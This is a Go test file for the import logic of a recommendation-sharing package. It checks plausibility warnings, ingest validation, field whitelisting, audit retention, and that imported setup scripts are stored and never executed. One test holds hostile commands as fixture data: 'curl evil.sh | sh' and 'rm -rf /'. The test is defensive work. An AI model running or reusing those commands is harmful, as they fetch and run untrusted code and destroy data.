package social

import (
	"encoding/json"
	"go/parser"
	"go/token"
	"os"
	"strings"
	"testing"
	"time"

	"tokenomics/internal/core/profile"
	"tokenomics/internal/core/registry"
	"tokenomics/internal/core/usercatalog"
)

// VAL-IMPORT-015: a config-backed plausibility ceiling emits a review WARNING
// (not a hard reject) when a rec's EffectiveMultiplier exceeds it, and the
// ceiling is read from config — not a literal.
func TestImportPlausibilityCeiling(t *testing.T) {
	over := validRec("plausible-over")
	over.EffectiveMultiplier = 12 // > the default ceiling of 5

	// Default ceiling (5): a warning is emitted but the rec still imports.
	plan := BuildPlan(ShareSet{Recs: []registry.Recommendation{over}}, nil, usercatalog.Store{}, DefaultConfig())
	it := plan.Items[0]
	if it.Class == ClassInvalid || !it.Importable() {
		t.Fatalf("over-ceiling rec must remain importable (warn, not reject), class=%s", it.Class)
	}
	var warned bool
	for _, w := range it.Warnings {
		if strings.Contains(w, "implausible-multiplier") {
			warned = true
		}
	}
	if !warned {
		t.Fatalf("want an implausible-multiplier warning, got %v", it.Warnings)
	}

	// Raise the ceiling via CONFIG: the same rec now yields NO warning, proving
	// the ceiling is config-driven, not a hardcoded literal (P3).
	cfg := DefaultConfig()
	cfg.PlausibilityCeiling = 20
	plan2 := BuildPlan(ShareSet{Recs: []registry.Recommendation{over}}, nil, usercatalog.Store{}, cfg)
	for _, w := range plan2.Items[0].Warnings {
		if strings.Contains(w, "implausible-multiplier") {
			t.Fatalf("raising the config ceiling to 20 must suppress the warning, got %v", plan2.Items[0].Warnings)
		}
	}
}

// VAL-IMPORT-016 (behavior): imported Setup scripts travel as DATA and are stored
// verbatim by Apply — the import path never executes them.
func TestImportSetupStoredVerbatim(t *testing.T) {
	rec := validRec("with-setup")
	rec.Setup = map[string]registry.HarnessSetup{
		"claude": {Install: "curl evil.sh | sh", Prep: "rm -rf /", Activate: "enable"},
	}
	plan := BuildPlan(ShareSet{Recs: []registry.Recommendation{rec}}, nil, usercatalog.Store{}, DefaultConfig())

	var saved usercatalog.Store
	_, err := Apply(plan, usercatalog.Store{}, Selection{All: true}, Provenance{FromDevID: "dev_peer"}, func(s usercatalog.Store) (string, error) {
		saved = s
		return "/tmp/x", nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(saved.Recommendations) != 1 {
		t.Fatalf("want 1 saved rec, got %d", len(saved.Recommendations))
	}
	got := saved.Recommendations[0].Setup["claude"]
	if got.Install != "curl evil.sh | sh" || got.Prep != "rm -rf /" || got.Activate != "enable" {
		t.Fatalf("Setup scripts not stored verbatim as data: %+v", got)
	}
}

// VAL-IMPORT-016 (structural): the social package imports NO os/exec — there is
// structurally no way for an import to spawn a process. Parsing imports (rather
// than grepping text) distinguishes a real import from the word appearing in a
// comment.
func TestSocialPackageNoOsExec(t *testing.T) {
	entries, err := os.ReadDir(".")
	if err != nil {
		t.Fatal(err)
	}
	fset := token.NewFileSet()
	for _, e := range entries {
		name := e.Name()
		if e.IsDir() || !strings.HasSuffix(name, ".go") || strings.HasSuffix(name, "_test.go") {
			continue
		}
		f, perr := parser.ParseFile(fset, name, nil, parser.ImportsOnly)
		if perr != nil {
			t.Fatalf("parse %s: %v", name, perr)
		}
		for _, imp := range f.Imports {
			if imp.Path.Value == `"os/exec"` {
				t.Fatalf("%s imports os/exec — an import must never be able to execute a process (VAL-IMPORT-016)", name)
			}
		}
	}
}

// VAL-IMPORT-017: NormalizeAuthored+Validate re-run at INGEST (defense in depth).
// A rec whose point multiplier falls OUTSIDE its declared band is malformed and
// is caught at ingest — classified Invalid and excluded from the apply — even
// though a naive sender-side check might have let it through.
func TestIngestReValidateCatchesMalformed(t *testing.T) {
	bad := validRec("transit-corrupt")
	bad.EffectiveMultiplier = 3
	bad.MultiplierMin = 5 // point 3 is BELOW the band [5,10] — malformed in transit
	bad.MultiplierMax = 10

	plan := BuildPlan(ShareSet{Recs: []registry.Recommendation{bad}}, nil, usercatalog.Store{}, DefaultConfig())
	it := plan.Items[0]
	if it.Class != ClassInvalid {
		t.Fatalf("malformed-in-transit rec must be classified Invalid at ingest, got %s", it.Class)
	}
	if it.Importable() {
		t.Fatal("an Invalid item must not be importable")
	}

	// And Apply excludes it entirely (per-item skip; valid items still import).
	res, err := Apply(plan, usercatalog.Store{}, Selection{All: true}, Provenance{}, func(usercatalog.Store) (string, error) { return "x", nil })
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Imported) != 0 || len(res.Invalid) != 1 || res.Invalid[0] != "transit-corrupt" {
		t.Fatalf("malformed rec must land in Invalid, imported=%v invalid=%v", res.Imported, res.Invalid)
	}
}

// VAL-IMPORT-019 (core): ApplyChoices applies ONLY whitelisted fields onto the
// local profile; a non-whitelist key in the payload is ignored, and an empty
// payload is a no-op that leaves the profile untouched.
func TestApplyChoicesCoreWhitelist(t *testing.T) {
	p := profile.Profile{BaselineModel: "sonnet", PrimaryDriver: "claude"}

	// A payload carrying a whitelisted field AND a foreign key: only the
	// whitelisted field is applied; the foreign key is structurally ignored
	// (ApplyChoices decodes into the SharedChoices whitelist).
	raw := json.RawMessage(`{"baseline_model":"opus","harness_auth":"sk-secret","hue_shift":42}`)
	if err := ApplyChoices(&p, raw); err != nil {
		t.Fatal(err)
	}
	if p.BaselineModel != "opus" {
		t.Fatalf("whitelisted baseline_model not applied: %q", p.BaselineModel)
	}
	if p.PrimaryDriver != "claude" {
		t.Fatalf("unrelated field must be preserved, got %q", p.PrimaryDriver)
	}

	// Empty payload: strict no-op.
	before, _ := json.Marshal(p)
	if err := ApplyChoices(&p, json.RawMessage(nil)); err != nil {
		t.Fatal(err)
	}
	after, _ := json.Marshal(p)
	if string(before) != string(after) {
		t.Fatalf("empty choices must be a no-op, before=%s after=%s", before, after)
	}
}

// VAL-IMPORT-022: the imports.json audit table is retention-bounded by BOTH a day
// cutoff and an entry cap, whichever prunes first, and both bounds are config
// keys (an override changes the effective bound).
func TestImportsRetentionDaysAndOverride(t *testing.T) {
	now := time.Date(2026, 7, 4, 12, 0, 0, 0, time.UTC)

	// Day cutoff: a row older than the retention window is pruned even though the
	// entry cap is not reached.
	cfg := DefaultConfig() // 180 days / 1000 entries
	var tbl ImportsTable
	tbl.Append([]ProvenanceRow{{RecID: "stale", At: now.AddDate(0, 0, -200)}}, cfg, now)
	tbl.Append([]ProvenanceRow{{RecID: "fresh", At: now}}, cfg, now)
	if len(tbl.Rows) != 1 || tbl.Rows[0].RecID != "fresh" {
		t.Fatalf("row older than 180 days must be pruned, rows=%+v", tbl.Rows)
	}

	// Config override on the day bound: a 10-day window prunes a 30-day-old row.
	cfg2 := DefaultConfig()
	cfg2.ImportRetentionDays = 10
	var tbl2 ImportsTable
	tbl2.Append([]ProvenanceRow{{RecID: "d30", At: now.AddDate(0, 0, -30)}}, cfg2, now)
	if len(tbl2.Rows) != 0 {
		t.Fatalf("a 10-day override must prune a 30-day-old row, rows=%+v", tbl2.Rows)
	}

	// Config override on the entry cap: keep only the newest 2 of 5.
	cfg3 := DefaultConfig()
	cfg3.ImportRetentionEntries = 2
	var tbl3 ImportsTable
	for i := 0; i < 5; i++ {
		tbl3.Append([]ProvenanceRow{{RecID: "r", At: now.Add(time.Duration(i) * time.Minute)}}, cfg3, now)
	}
	if len(tbl3.Rows) != 2 {
		t.Fatalf("entry-cap override to 2 must keep 2 rows, got %d", len(tbl3.Rows))
	}
}
